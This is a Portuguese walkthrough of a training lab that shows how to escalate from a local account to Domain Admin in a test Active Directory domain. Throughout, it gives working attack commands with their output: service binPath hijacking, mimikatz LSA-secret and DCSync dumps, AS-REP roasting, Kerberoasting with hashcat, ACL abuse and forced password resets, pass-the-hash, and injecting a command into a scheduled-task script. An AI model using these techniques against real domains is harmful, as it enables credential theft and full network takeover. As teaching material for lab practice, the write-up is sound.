# Resolução comentada do laboratório de Active Directory

**Nota:** este guia explica a resolução do laboratório de forma simples, para que os alunos possam reproduzir os passos no próprio ambiente. Ele não cobre OPSEC nem técnicas de evasão.

> Os nomes, grupos e senhas deste texto vêm de um ambiente de exemplo. No seu
> laboratório, eles serão diferentes. As senhas, os hashes e o `codigo_lote` do
> exemplo foram ocultados com `█████`. A prática começa por RDP no `WS01`, com
> a conta local `WS01\aluno`. O `DC01` não tem IP público.

---

## Como o cenário funciona

Cada instalação cria seu próprio cenário a partir de uma seed. Os nomes de
usuários e grupos variam, mas a estrutura do exercício é a mesma.

O objetivo final era sempre o mesmo: ler o arquivo `\\DC01\pessoal\cadastro_colaboradores_2026.csv`
(campo `codigo_lote`), legível **somente por Domain Admins**. Para chegar lá havia **duas formas de
entrar no domínio** e, de dentro, **dois caminhos independentes** até uma conta Domain Admin.

![Visão geral: duas entradas no domínio e dois caminhos (A: abuso de ACLs → DCSync; B: Kerberoasting → tarefa agendada) até Domain Admin](img/visao-geral.svg)

### O que era esperado encontrar

**1. Entrada no domínio.** Na primeira máquina, acessada com o usuário local `aluno`, havia duas
formas principais de obter uma credencial válida do domínio:

- **AS-REP Roasting**: na área de trabalho havia uma lista de usuários; um deles estava com a
  pré-autenticação do Kerberos desabilitada, permitindo solicitar uma resposta AS-REP e recuperar a
  senha offline com a `rockyou.txt`.
- **Elevação local + dump de credencial**: explorar um serviço vulnerável para elevar privilégios
  até `NT AUTHORITY\SYSTEM`. Uma conta de domínio era usada por um serviço, e com privilégios
  elevados era possível extrair a credencial dessa conta dos segredos da LSA.

**2. Caminhos até Domain Admin.** Qualquer uma das credenciais acima dava início a qualquer um dos
dois caminhos:

- **Caminho A: abuso de ACLs → DCSync.** `GenericWrite` sobre um grupo → `WriteOwner` sobre um
  segundo grupo → `ForceChangePassword` sobre um usuário cuja descrição apontava para o file server →
  leitura de um arquivo com credenciais no share → `GenericAll` sobre um grupo de TI → esse grupo
  tinha direito de replicação, permitindo **DCSync** e a extração do hash de uma conta Domain Admin.
- **Caminho B: Kerberoasting → automação no DC.** Uma conta com SPN era kerberoastável →
  `WriteDacl` sobre um grupo → `ForceChangePassword` sobre outro usuário → esse usuário podia
  **modificar um script** executado a cada 30 minutos por uma conta Domain Admin. Bastava alterar o
  script para agir com os privilégios dessa conta (por exemplo, se adicionar ao grupo Domain Admins).

---

## Cenário

- **Ponto de partida:** conta local `WS01\aluno`, sem privilégio e sem credencial de domínio.
- **Objetivo:** ler `\\DC01\pessoal\cadastro_colaboradores_2026.csv` (campo `codigo_lote`), legível
  **somente por Domain Admins**.
- **Ambiente:** domínio `ad.lab.test`. `DC01` é controlador de domínio, servidor de
  arquivos e executor da tarefa agendada. `WS01` é a máquina do aluno e recebe RDP
  pelo IP público liberado para os endereços autorizados.

---

## Preparação

### Acesso

Conecte por **RDP** ao IP público do WS01 como `WS01\aluno` (IP e senha local saem de `./lab.sh info`
na máquina onde você subiu o lab). Se o RDP não abrir, libere seu IP: `./lab.sh access add`.

### Baixar o toolkit (pasta temp do WS01)

O WS01 tem acesso à internet. Este guia usa ferramentas simples para facilitar o acompanhamento, mas você pode escolher outras. Baixe as que for usar em uma pasta temporária:

```powershell
iwr https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/dev/Recon/PowerView.ps1 -OutFile PowerView.ps1
iwr https://raw.githubusercontent.com/HarmJ0y/ASREPRoast/master/ASREPRoast.ps1 -OutFile ASREPRoast.ps1
iwr https://github.com/gentilkiwi/mimikatz/releases/latest/download/mimikatz_trunk.zip -OutFile mimikatz.zip
Expand-Archive mimikatz.zip -DestinationPath . -Force          # usa .\x64\mimikatz.exe
iwr https://github.com/SpecterOps/SharpHound/releases/latest/download/SharpHound.zip -OutFile SharpHound.zip
Expand-Archive SharpHound.zip -DestinationPath .\sharphound -Force
```

As ferramentas e para que servem:

| Ferramenta | Para quê |
|---|---|
| **PowerView.ps1** (PowerSploit) | enumeração, abuso de ACL **e** Kerberoasting (`Invoke-Kerberoast`) |
| **ASREPRoast.ps1** (HarmJ0y) | AS-REP roasting em PowerShell puro (`Get-ASREPHash`) |
| **mimikatz.exe** | LSA secrets e DCSync |
| **SharpHound.exe** | coleta o grafo para o **BloodHound CE** |


### Sessão (variáveis) + a regra do `-Server`/`-Domain`

Cole este bloco **uma vez por janela do PowerShell**. A primeira parte você já sabe; os **nomes você
preenche conforme descobre (dump, AS-REP, BloodHound)**:

```powershell
$dom='ad.lab.test'; $nb='AD'
$dc='10.80.1.4'                 # IP do DC01 (padrão). Confirme: nslookup ad.lab.test
. .\PowerView.ps1
function Cred($u,$p){ New-Object pscredential("$nb\$u",(ConvertTo-SecureString $p -AsPlainText -Force)) }
$newpw='Reset!2026Lab'          # senha que VOCÊ define nos ForceChangePassword
$pii='\\DC01\pessoal\cadastro_colaboradores_2026.csv'   # alvo final (só Domain Admins)

# Preencha conforme for encontrando:
$servico=''                 # seção 3 (LSA secret)
$asrep=''                 # seção 5 (AS-REP)
$spn=''                         # seção 8 (Kerberoast)
$arquivos=''               # A3
$suporte=''                    # A4 (loot no share)
$automacao=''                  # B3
$taskda=''                   # Domain Admin que roda a tarefa
$gti=''              # A5 (GenericAll → DCSync)
$gaa=''                   # B2 (WriteDacl)
$g1='…'; $g2='…'; $gtiauto='…'             # descubra no BloodHound (Caminho de elevação de privilégio através do kerberoasting)
```

> **Neste lab, a descoberta automática do DC falha. Para usar o PowerView:**
> - **Leituras e ACL** (`Get-Domain*`, `Set-DomainObjectOwner`, `Add-DomainObjectAcl`, `Invoke-Kerberoast`): acrescente **`-Server $dc`**.
> - **Escritas de conta** (`Add-DomainGroupMember`, `Set-DomainUserPassword`): acrescente **`-Domain $dom`**. Esses comandos não aceitam `-Server`; sem o domínio, falham com `0x80005000`.
> - Você está logado como a conta **local `aluno`** (sem token de domínio). Passe sempre `-Credential`,
>   ou abra `runas /netonly /user:$nb\<conta> powershell`, recarregue o PowerView e repita **sem** `-Credential`.

---

## 1. Reconhecimento inicial da máquina

**Problema.** O acesso inicial é uma conta **local**, sem privilégio e sem credencial de domínio. Antes de
qualquer coisa, confirme que nada do alvo abre pelo atalho e levante o terreno do WS01.

### Contexto e negativas (prova de que não há atalho)

```powershell
whoami /all                                           # conta local, sem Administrators
Get-Content "\\DC01\suporte\readme_credenciais.txt"   # deve dar acesso negado
Get-Content $pii                                       # ALVO: deve dar acesso negado
Get-Content C:\Users\Public\Desktop\usuarios.txt      # DEVE abrir (nomes reais + falsos)
```

```text
PS C:\...\adlab> Get-Content "\\DC01\suporte\readme_credenciais.txt"
Get-Content : Cannot find path '\\DC01\suporte\readme_credenciais.txt' because it does not exist.

PS C:\...\adlab> Get-Content $pii
Get-Content : Cannot find path '\\DC01\pessoal\cadastro_colaboradores_2026.csv' because it does not exist.

PS C:\...\adlab> Get-Content C:\Users\Public\Desktop\usuarios.txt
beatriz.dias
elena.cardoso
felipe.pinto
larissa.ferreira
beatriz.macedo
otavio.costa
sofia.silva
caio.pereira
karina.teixeira
elena.lima
leonardo.silva
patricia.ferreira
ines.martins
gabi.martins

PS C:\...\adlab> net localgroup administrators
Alias name     administrators
Members
-------------------------------------------------------------------------------
AD\Domain Admins
labadmin
The command completed successfully.
```

> O `aluno` **não** está em `Administrators` e os compartilhamentos do alvo não abrem. A
> lista `usuarios.txt` mistura nomes reais e falsos (é o insumo do AS-REP) e não marca qual conta é a
> vulnerável.

### Levantar vetores locais

Procure serviços mal configurados. Um deles permite a elevação da próxima seção:

```powershell
Get-CimInstance Win32_Service | Where-Object { $_.StartName -match 'LocalSystem|SYSTEM' } |
  Select-Object Name,StartName,PathName
sc.exe qc LabUpdater
sc.exe sdshow LabUpdater
```

```text
PS C:\...\adlab> sc.exe qc LabUpdater
SERVICE_NAME: LabUpdater
        TYPE               : 10  WIN32_OWN_PROCESS
        START_TYPE         : 3   DEMAND_START
        BINARY_PATH_NAME   : C:\LabSvc\LabAgent.exe
        SERVICE_START_NAME : LocalSystem

PS C:\...\adlab> sc.exe sdshow LabUpdater
D:(A;;CCDCLCSWRPWPDTLOCRRC;;;S-1-5-21-3803611637-2187931054-2019172783-1000)(A;;CCLCSWRPWPDTLOCRRC;;;SY)(A;;CCDCLCSWRPWPDTLOCRSDRCWDWO;;;BA)(A;;CCLCSWLOCRRC;;;IU)(A;;CCLCSWLOCRRC;;;SU)
```

> A primeira ACE (`...RPWPDTLOCRRC...`) é concedida ao **SID do `aluno`** (`...-1000`): inclui
> `WP`/`DC` (reconfigurar o serviço) e `RP` (iniciá-lo). O serviço roda como `LocalSystem`, logo, o
> `aluno` controla o que o SYSTEM executa.

---

## 2. Elevação de privilégio local no WS01

**Problema.** O serviço `LabUpdater` roda como `LocalSystem` e sua **DACL foi afrouxada**: o `aluno`
pode reconfigurar o `binPath`. Quem controla o que um serviço SYSTEM executa, executa como **SYSTEM**.

### Exploração

```cmd
sc.exe config LabUpdater binPath= "cmd.exe /c net localgroup administrators WS01\aluno /add"
sc.exe start LabUpdater
```

O serviço "falha ao iniciar" (o binário não é um serviço de verdade), mas o `binPath` já executou
como SYSTEM. **Faça logoff e logon de novo** no RDP para pegar um token novo e confirme:

```text
PS C:\...\adlab> sc.exe config LabUpdater binPath= "cmd.exe /c net localgroup administrators WS01\aluno /add"
[SC] ChangeServiceConfig SUCCESS

PS C:\...\adlab> sc.exe start LabUpdater
[SC] StartService FAILED 1053: The service did not respond to the start or control request in a timely fashion.

PS C:\...\adlab> net localgroup administrators
Members
-------------------------------------------------------------------------------
AD\Domain Admins
aluno
labadmin
The command completed successfully.
```

**Referência:** MITRE ATT&CK [T1543.003: Windows Service](https://attack.mitre.org/techniques/T1543/003/) · Microsoft Learn: *"Service security and access rights"*.

---

## 3. Dump das credenciais de domínio (LSA secrets)

**Problema.** Um segundo serviço (`LabAgent`) roda sob uma **conta de domínio**. Para subir sozinho no
boot, o Windows guarda a senha dessa conta num **LSA secret** (`_SC_LabAgent`), recuperável em claro
por um **administrador local**. Neste laboratório, essa leitura funciona.

### Exploração

Após o logoff/logon da seção anterior sua sessão já é administradora. Abra o PowerShell **como
administrador** e:

```powershell
.\x64\mimikatz.exe "privilege::debug" "token::elevate" "lsadump::secrets" "exit"
# no resultado, procure o segredo _SC_LabAgent -> usuário de domínio + senha em claro
```

```text
mimikatz(commandline) # privilege::debug
Privilege '20' OK

mimikatz(commandline) # token::elevate
SID name : NT AUTHORITY\SYSTEM
 -> Impersonated !

mimikatz(commandline) # lsadump::secrets
Domain : WS01
SysKey : █████
[... $MACHINE.ACC, DefaultPassword, DPAPI_SYSTEM, NL$KM omitidos ...]

Secret  : _SC_LabAgent / service 'LabAgent' with username : AD\karina.teixeira
cur/text: █████

mimikatz(commandline) # exit
```

> Credencial de domínio obtida: **`AD\karina.teixeira`** (senha ocultada). Preencha `$servicoPw`.

> **Alternativa offline (AV-friendly).** `reg save HKLM\SECURITY sec` + `reg save HKLM\SYSTEM sys`,
> copie para a máquina de ataque e rode `secretsdump.py -security sec -system sys LOCAL`.

**Referência:** MITRE ATT&CK [T1003.004: LSA Secrets](https://attack.mitre.org/techniques/T1003/004/) · Microsoft Learn: *"Cached and stored credentials"*.

---

## 4. Validação das credenciais

**Problema.** LSA secret recuperado ≠ credencial válida. Confirme que a conta autentica no domínio
**antes** de montar qualquer cadeia em cima dela.

```powershell
# 1) autenticação Windows: "concluído com êxito" = o DC validou a senha (senha errada daria erro 1326)
net use \\DC01\IPC$ /user:$nb\$servico $servicoPw
net use \\DC01\IPC$ /delete

# 2) bind LDAP com a mesma credencial (prova que serve para enumerar o domínio)
Get-DomainUser -Identity $servico -Server $dc -Credential (Cred $servico $servicoPw) | Select samaccountname,memberof
```

```text
PS C:\Temp> net use \\DC01\IPC$ /user:$nb\$servico $servicoPw
The command completed successfully.

PS C:\Temp> Get-DomainUser -Identity $servico -Server $dc -Credential (Cred $servico $servicoPw) | Select samaccountname,memberof
samaccountname  memberof
--------------  --------
karina.teixeira
```

> **Autenticou ≠ autorizado.** O `net use` dizer "concluído com êxito" só prova que a **senha está
> certa**. O acesso a cada compartilhamento ainda depende das permissões. Por isso, o alvo continua negado por
> enquanto.

---

## 5. AS-REP Roasting (segunda entrada)

**Problema.** Uma conta do domínio está com *"Do not require Kerberos preauthentication"*. Dá para
pedir um AS-REP e receber material cifrado com o hash da senha **sem autenticar**, quebrável offline.
Ela dá uma **segunda credencial de domínio**, independente da conta de serviço.

### Descoberta

Quem, da lista `usuarios.txt`, devolve um hash AS-REP é a conta vulnerável (não precisa de credencial):

```powershell
. .\ASREPRoast.ps1
Get-Content C:\Users\Public\Desktop\usuarios.txt | ForEach-Object {
  try { Get-ASREPHash -UserName $_ -Domain $dom -Server $dc } catch {}
} | Tee-Object asrep.txt
```

```text
PS C:\Temp> Get-Content C:\Users\Public\Desktop\usuarios.txt | ForEach-Object {
>>   try { Get-ASREPHash -UserName $_ -Domain $dom -Server $dc } catch {}
>> } | Tee-Object asrep.txt
$krb5asrep$patricia.ferreira@ad.lab.test:█████  (hash completo ocultado)
```

> **Alternativa (Impacket).** `GetNPUsers.py ad.lab.test/ -dc-ip $dc -usersfile usuarios.txt -no-pass -format hashcat -outputfile asrep.txt`

### Exploração

Copie `asrep.txt` para a sua máquina de ataque e quebre com hashcat + rockyou:

```bash
hashcat -m 18200 asrep.txt rockyou.txt --potfile-disable
```

```text
$krb5asrep$patricia.ferreira@ad.lab.test:█████...█████:█████   <- (senha recuperada)

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 18200 (Kerberos 5, etype 23, AS-REP)
Time.Started.....: Thu Dec 10 15:16:29 2026
Time.Estimated...: Thu Dec 10 15:16:29 2026 (0 secs)
Recovered........: 1/1 (100.00%) Digests
```

> Segunda credencial de domínio: **`AD\patricia.ferreira`** (quebrou em segundos, senha fraca).
> Preencha `$asrepPw` e confirme com `Get-DomainUser -Identity $asrep -Server $dc -Credential (Cred $asrep $asrepPw)`.

A partir daqui `$servico` **e** `$asrep` são **entradas equivalentes**: as duas têm o mesmo controle
de saída (GenericWrite no primeiro grupo) e as duas podem iniciar os caminhos seguintes.

**Referência:** MITRE ATT&CK [T1558.004: AS-REP Roasting](https://attack.mitre.org/techniques/T1558/004/) · Microsoft Learn: *"Kerberos pre-authentication"* (`DONT_REQ_PREAUTH`).

---

## 6. Coleta e análise no BloodHound

**Problema.** Com uma credencial de domínio na mão, colete o grafo. Mas **o "Shortest Paths to Domain
Admins" vem vazio a partir da sua conta**. Nem todo caminho até DA aparece como uma
aresta que o BloodHound enxerga.

### Coleta

```powershell
.\sharphound\SharpHound.exe --collectionmethods All --ldapusername $servico --ldappassword $servicoPw --domain $dom --domaincontroller $dc
```

```text
... Resolved Collection Methods: Group, LocalAdmin, ..., ACL, ..., SPNTargets, ...
... Status: 465 objects finished (+465 93)/s -- Using 57 MB RAM
... Enumeration finished in 00:00:05
... SharpHound Enumeration Completed! Happy Graphing!
```

Importe o `.zip` no **BloodHound CE** e marque a sua conta (`$servico` ou `$asrep`) como **Owned**.

### Por que o caminho "quebra"

Rode *Shortest Paths to Domain Admins*: **não há caminho a partir da sua conta**. Os dois percursos
reais saem do grafo de ACL em algum ponto:

- A cadeia de ACLs chega a um usuário que **lê um `.txt` com senha num compartilhamento**. "Ler arquivo de
  share com credencial em claro" **não é aresta do BloodHound**.
- A outra subida termina numa **tarefa agendada que roda um script gravável como DA**. "Editar
  script que uma scheduled task executa como DA" **também não é aresta do BloodHound**.

A partir daí, observe o controle de saída (*Outbound Object Control*) da conta que você tem e
siga a cadeia nó a nó, até o grafo parar. Onde ele para, o próximo passo está fora dele (um share,
uma tarefa). Depois você **volta ao BloodHound buscando pela conta nova** e continua. Use esse
controle de saída para preencher `$g1`, `$g2`, `$arquivos`, `$spn`, `$gaa`, `$automacao` e os nomes
dos grupos conforme avança nas seções 7 e 8.

---

## 7. Caminho A: Cadeia de ACLs → DCSync

**Problema.** A conta de entrada tem **GenericWrite** sobre um grupo; a partir dele uma cadeia de
delegações mal configuradas chega a um usuário que lê uma senha num compartilhamento. A conta
encontrada nesse arquivo tem direito de **replicação (DCSync)** na raiz do domínio.

```powershell
$cEntrada = Cred $servico $servicoPw      # este exemplo usa a conta de serviço
```

### A1: GenericWrite em `$g1` → auto-inclusão

No BloodHound, o primeiro salto do seu controle de saída: `GenericWrite` sobre o grupo `$g1`.

![BloodHound: GenericWrite da conta de entrada sobre o primeiro grupo](img/genericwrite.png)

```powershell
Add-DomainGroupMember -Identity $g1 -Members $servico -Domain $dom -Credential $cEntrada
Get-DomainGroupMember -Identity $g1 -Server $dc -Credential $cEntrada | Select membername
```

```text
PS C:\Temp> Add-DomainGroupMember -Identity $g1 -Members $servico -Domain $dom -Credential $cEntrada
PS C:\Temp> Get-DomainGroupMember -Identity $g1 -Server $dc -Credential $cEntrada | Select membername
MemberName
----------
karina.teixeira
```

### A2: WriteOwner em `$g2` → tomar posse e entrar

`$g1` tem **WriteOwner** sobre `$g2` (próximo nó no grafo). Tome posse, dê-se direitos e entre:

![BloodHound: WriteOwner do primeiro grupo sobre o segundo](img/writeowner.png)

```powershell
Set-DomainObjectOwner -Identity $g2 -OwnerIdentity $servico -Server $dc -Credential $cEntrada
Add-DomainObjectAcl   -TargetIdentity $g2 -PrincipalIdentity $servico -Rights All -Server $dc -Credential $cEntrada
Add-DomainGroupMember -Identity $g2 -Members $servico -Domain $dom -Credential $cEntrada
Get-DomainGroupMember -Identity $g2 -Server $dc -Credential $cEntrada | Select membername
```

```text
MemberName
----------
karina.teixeira
```

> **Deve falhar antes do A2.** `Add-DomainGroupMember -Identity $g2 ...` → negado (só havia
> GenericWrite em `$g1`, não em `$g2`).

### A3: ForceChangePassword em `$arquivos`

`$g2` tem **ForceChangePassword** sobre `$arquivos` (último nó de ACL visível no grafo). Redefina a
senha para uma que você conheça (`$newpw`):

![BloodHound: ForceChangePassword do segundo grupo sobre o usuário de arquivos](img/forcechangepassword1.png)

```powershell
$arquivos='larissa.ferreira'
Set-DomainUserPassword -Identity $arquivos -AccountPassword (ConvertTo-SecureString $newpw -AsPlainText -Force) -Domain $dom -Credential $cEntrada
$cArquivos = Cred $arquivos $newpw
```

```text
PS C:\Temp> Set-DomainUserPassword -Identity $arquivos -AccountPassword (ConvertTo-SecureString $newpw -AsPlainText -Force) -Domain $dom -Credential $cEntrada
PS C:\Temp>   # sem erro = senha redefinida
```

### A4: Onde o grafo termina: credencial no compartilhamento `suporte`

No BloodHound, `$arquivos` **não tem controle de saída para DA**. A cadeia de ACL acaba aqui, mas a
descrição/função dele aponta para o file server: `$arquivos` **pode ler o share `suporte`**, e lá está
um `.txt` com a senha de outro usuário.

```powershell
net use \\DC01\suporte /user:$nb\$arquivos $newpw
Get-Content \\DC01\suporte\readme_credenciais.txt     # mostra a senha de <suporte>
net use \\DC01\suporte /delete
```

```text
PS C:\Temp> Get-Content \\DC01\suporte\readme_credenciais.txt
Procedimento de suporte N2: acesso ao console interno.
Conta de servico de suporte: beatriz.dias
Senha atual: █████
(rotação trimestral pendente)
```

> Credencial obtida no compartilhamento: **`AD\beatriz.dias`** (senha ocultada). Preencha `$suporte`/`$suportePw`.

### A5: Volta ao BloodHound: `$suporte` tem GenericAll em `$gti`

Agora **busque `$suporte` no BloodHound**: o controle de saída dele é **GenericAll** sobre o grupo
`$gti`, e esse grupo **tem DCSync** na raiz. Aí sim o *Shortest Path* de `$suporte` até Domain Admins
aparece. Entre no grupo:

![BloodHound: GenericAll de beatriz.dias sobre o grupo de TI](img/genericall-suporte.png)

```powershell
Add-DomainGroupMember -Identity $gti -Members $suporte -Domain $dom -Credential (Cred $suporte $suportePw)
Get-DomainGroupMember -Identity $gti -Server $dc -Credential $cEntrada | Select membername
```

```text
PS C:\Temp> $gti='GG_MARKETING_ADMINS_56'
PS C:\Temp> Add-DomainGroupMember -Identity $gti -Members $suporte -Domain $dom -Credential (Cred $suporte $suportePw)
PS C:\Temp> Get-DomainGroupMember -Identity $gti -Server $dc -Credential $cEntrada | Select membername
MemberName
----------
beatriz.dias
```

### A6: DCSync → Domain Admin → ler o alvo

`$gti` tem direito de replicação. O grafo completo até o domínio:

![BloodHound: beatriz.dias → GenericAll → GG_MARKETING_ADMINS_56 → DCSync no domínio](img/DCSync.png)


Replique o `krbtgt` (prova de replicação) e a conta Domain Admin (`labadmin`, RID 500):

```powershell
runas /netonly /user:$nb\$suporte ".\x64\mimikatz.exe"
#   lsadump::dcsync /domain:ad.lab.test /user:AD\krbtgt      (prova da replicação)
#   lsadump::dcsync /domain:ad.lab.test /user:AD\labadmin    (hash NT do DA)
```

```text
mimikatz # lsadump::dcsync /domain:ad.lab.test /user:AD\krbtgt
Object RDN           : krbtgt
  Hash NTLM: █████

mimikatz # lsadump::dcsync /domain:ad.lab.test /user:AD\labadmin
Object RDN           : labadmin
Object Relative ID   : 500
  Hash NTLM: █████
```

Com o hash do `labadmin`, assuma o contexto de DA (Pass-the-Hash, a partir de um terminal com admin
local do WS01) e leia o alvo:

```powershell
.\x64\mimikatz.exe "privilege::debug" "sekurlsa::pth /user:labadmin /domain:ad.lab.test /ntlm:█████ /run:powershell" "exit"
# na sessão de DA aberta:
Get-Content $pii
```

```text
PS C:\Windows\system32> Get-Content $pii
"matricula","nome",...,"codigo_lote"
"FICT-001","Ana Exemplo",...,"█████"
"FICT-002","Bruno Modelo",...,"█████"
...
```

> **Deve falhar antes do A5/A6.** DCSync com `$cEntrada` → negado (sem direito de replicação).

**Referência:** MITRE ATT&CK [T1098: Account Manipulation](https://attack.mitre.org/techniques/T1098/) e [T1003.006: DCSync](https://attack.mitre.org/techniques/T1003/006/) · Microsoft Learn: *"Delegating the permission to synchronize directory changes"*.

---

## 8. Caminho B: Kerberoasting → tarefa agendada no DC

O segundo caminho começa com uma conta de serviço com SPN. No BloodHound, ela tem
**WriteDacl** sobre um grupo e depois **ForceChangePassword** sobre um usuário. A sequência
continua fora do grafo: esse usuário é membro de um grupo com **Modify** no compartilhamento
`automacao`, cujo `sync.ps1` é executado por uma **tarefa agendada no DC como Domain Admin** a cada 30
min. Escrever no script = execução como DA.

### B1: Kerberoasting das contas com SPN

**A consulta retorna várias contas com SPN.** O lab também cria contas de distração
roastáveis, com SPN e RC4, iguais à real na aparência: não dá para saber de antemão qual é a boa só
olhando o SPN ou o tipo de criptografia. A diferença está em dois lugares:

- **A senha.** Só a conta do caminho tem senha fraca (do conjunto incluído em `rockyou`); as contas de distração têm senhas fortes.
- **O caminho (BloodHound).** Entre as que caírem, a que importa é a que tem **controle de saída**: o
  **WriteDacl** sobre o grupo de automação (`$gaa`). As demais contas não levam a esse caminho.

Liste quem tem SPN e peça o ticket de **todas** (sem `-Identity`):

```powershell
Get-DomainUser -SPN -Server $dc -Credential $cEntrada | Select samaccountname,serviceprincipalname
Invoke-Kerberoast -OutputFormat Hashcat -Server $dc -Credential $cEntrada |
  Select-Object -ExpandProperty Hash | Tee-Object krb.txt
```

```bash
hashcat -m 13100 krb.txt rockyou.txt --potfile-disable
```

```text
PS C:\Temp> Get-DomainUser -SPN -Server $dc -Credential $cEntrada | Select samaccountname,serviceprincipalname
samaccountname  serviceprincipalname
--------------  --------------------
bruno.silva     HTTP/app-bruno.silva.local
enzo.martins    HTTP/app-enzo.martins.local
helena.mendes   HTTP/app-helena.mendes.local
hugo.cunha      HTTP/app-hugo.cunha.local
olivia.castro   HTTP/app-olivia.castro.local
tatiana.costa   HTTP/app-tatiana.costa.local
tatiana.martins HTTP/app-tatiana.martins.local
krbtgt          kadmin/changepw
sofia.silva     MSSQLSvc/db-sofia.silva.ad.lab.test:1433
```

```text
$krb5tgs$23$*sofia.silva$ad.lab.test$MSSQLSvc/...*$█████...█████:█████   <- (única que quebrou)

Session..........: hashcat
Status...........: Exhausted
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Recovered........: 1/8 (12.50%) Digests   <- 7 decoys NÃO quebraram
```

> Neste exemplo, **só `sofia.silva` teve a senha recuperada**. Essa é a conta `$spn`. Preencha
> `$spnPw` e confirme no BloodHound que é ela que tem o **WriteDacl** de saída.

```powershell
$spn='sofia.silva';  $spnPw='█████'
$cSpn = Cred $spn $spnPw
```

> **Alternativa (Impacket).** `GetUserSPNs.py ad.lab.test/<servico>:'<senha>' -dc-ip $dc -request -outputfile krb.txt` (sem nome de usuário no final = pede todas).

### B2: WriteDacl em `$gaa`

No BloodHound, o controle de saída de `$spn`: **WriteDacl** sobre `$gaa`. Com WriteDacl você reescreve
a DACL do grupo. No exemplo, a conta recebe **GenericAll** (`-Rights All`):

![BloodHound: WriteDacl de sofia.silva sobre o grupo de automação](img/writeDacl2.png)

```powershell
Add-DomainObjectAcl   -TargetIdentity $gaa -PrincipalIdentity $spn -Rights All -Server $dc -Credential $cSpn
Add-DomainGroupMember -Identity $gaa -Members $spn -Domain $dom -Credential $cSpn
Get-DomainGroupMember -Identity $gaa -Server $dc -Credential $cSpn | Select membername
```

```text
PS C:\Temp> $gaa='GG_TI_SERVICOS_78'
PS C:\Temp> Add-DomainObjectAcl   -TargetIdentity $gaa -PrincipalIdentity $spn -Rights All -Server $dc -Credential $cSpn
PS C:\Temp> Add-DomainGroupMember -Identity $gaa -Members $spn -Domain $dom -Credential $cSpn
PS C:\Temp> Get-DomainGroupMember -Identity $gaa -Server $dc -Credential $cSpn | Select membername
MemberName
----------
sofia.silva
```

> **Se der `Access is denied` no `$Group.Save()`:** confira o uso de `-Rights WriteMembers`. A ACE só
> de *member* nem sempre é honrada pela escrita do `Add-DomainGroupMember`. Use **`-Rights All`**
> (como acima). Se ainda negar, seu contexto não reflete a ACE nova: abra um logon limpo com
> `runas /netonly /user:$nb\$spn powershell`, recarregue o PowerView e repita **sem** `-Credential`.

### B3: ForceChangePassword em `$automacao`

`$gaa` tem **ForceChangePassword** sobre `$automacao` (próximo nó). Redefina:

![BloodHound: ForceChangePassword do grupo de automação sobre otavio.costa](img/ForceChangePassword2.png)

```powershell
$automacao='otavio.costa'
Set-DomainUserPassword -Identity $automacao -AccountPassword (ConvertTo-SecureString $newpw -AsPlainText -Force) -Domain $dom -Credential $cSpn
$cAuto = Cred $automacao $newpw        # membro de $gtiauto, que tem Modify no share 'automacao'
```

```text
PS C:\Temp> Set-DomainUserPassword -Identity $automacao -AccountPassword (ConvertTo-SecureString $newpw -AsPlainText -Force) -Domain $dom -Credential $cSpn
PS C:\Temp>   # sem erro = senha redefinida
```

### B4: Fazer a tarefa te promover a Domain Admin

No BloodHound, `$automacao` não tem controle de saída para DA. A cadeia de ACL acaba aqui, mas ele é
membro de `$gtiauto`, que tem **Modify** no `sync.ps1`, e esse script roda como DA. Repare: o
`$taskda` tem **só leitura** na pasta `automacao`, e o alvo (`pessoal`) só é legível por **Domain
Admins**, então não adianta mandar a tarefa *copiar* o arquivo. Mande-a fazer o que só um DA pode:
**te colocar no Domain Admins**.

Antes de mexer, confira quem é DA:

![BloodHound: membros atuais de Domain Admins (baseline)](img/domain_admins.png)

```powershell
Get-DomainGroupMember -Identity 'Domain Admins' -Server $dc -Credential $cSpn | Select membername
```

```text
MemberName
----------
beatriz.macedo
labadmin
```

Edite o `sync.ps1` com a conta `$automacao`, que tem permissão de escrita no compartilhamento.
No exemplo, a linha adiciona `$spn` ao grupo Domain Admins:

```powershell
net use \\DC01\automacao /user:$nb\$automacao $newpw
$inj = "try { net group `"Domain Admins`" $spn /add } catch {}"
Add-Content -Path \\DC01\automacao\sync.ps1 -Value $inj
Get-Content \\DC01\automacao\sync.ps1            # confirme a linha no fim
net use \\DC01\automacao /delete
```

```text
PS C:\Temp> Get-Content \\DC01\automacao\sync.ps1
# sync.ps1: rotina de sincronizacao de TI.
# Observacao: executada automaticamente a cada 30 minutos
# pela conta administrativa de automacao (tarefa agendada no controlador).
$proof = Join-Path 'C:\LabProof' 'last-run.txt'
"[$(Get-Date -Format o)] executado por $(whoami)" | Set-Content -Path $proof -Encoding UTF8
try { net group "Domain Admins" sofia.silva /add } catch {}
```

> **Deve falhar antes do B3.** Escrever em `\\DC01\automacao\sync.ps1` como `aluno`/`$servico` → negado.

### B5: A tarefa roda como DA → você vira DA → lê o alvo

A tarefa `TI-Sync` executa o `sync.ps1` como `$taskda` (DA) a cada 30 min. **Aguarde o próximo ciclo**
(até 30 min). Quando rodar, `$spn` entra no Domain Admins, e isso **só** é possível porque o executor
é DA. Compare com a lista anterior:

```powershell
Get-DomainGroupMember -Identity 'Domain Admins' -Server $dc -Credential $cSpn | Select membername
```

```text
MemberName
----------
beatriz.macedo
sofia.silva      <- adicionada pela tarefa (executada como DA)
labadmin
```

Com `$spn` no Domain Admins, abra uma **nova sessão** para receber as permissões do grupo e leia o
arquivo:

```powershell
runas /netonly /user:$nb\$spn powershell
# na janela nova:
Get-Content \\DC01\pessoal\cadastro_colaboradores_2026.csv    # confira o codigo_lote
```

```text
PS C:\Windows\system32> Get-Content \\DC01\pessoal\cadastro_colaboradores_2026.csv
"matricula","nome",...,"codigo_lote"
"FICT-001","Ana Exemplo",...,"█████"
"FICT-002","Bruno Modelo",...,"█████"
...
```

**Referência:** MITRE ATT&CK [T1558.003: Kerberoasting](https://attack.mitre.org/techniques/T1558/003/) e [T1053.005: Scheduled Task](https://attack.mitre.org/techniques/T1053/005/) · Microsoft Learn: *"Service principal names"* e *"Task Scheduler"*.

---

## Objetivo: código lote

Os dois caminhos terminam lendo `\\DC01\pessoal\cadastro_colaboradores_2026.csv`: pelo **A**, com o
hash de um Domain Admin replicado (Pass-the-Hash); pelo **B**, promovendo uma conta sua a Domain Admin
pela tarefa agendada e lendo o CSV com ela. O `codigo_lote` dentro do CSV é a prova de conclusão
(**ocultado neste documento**).

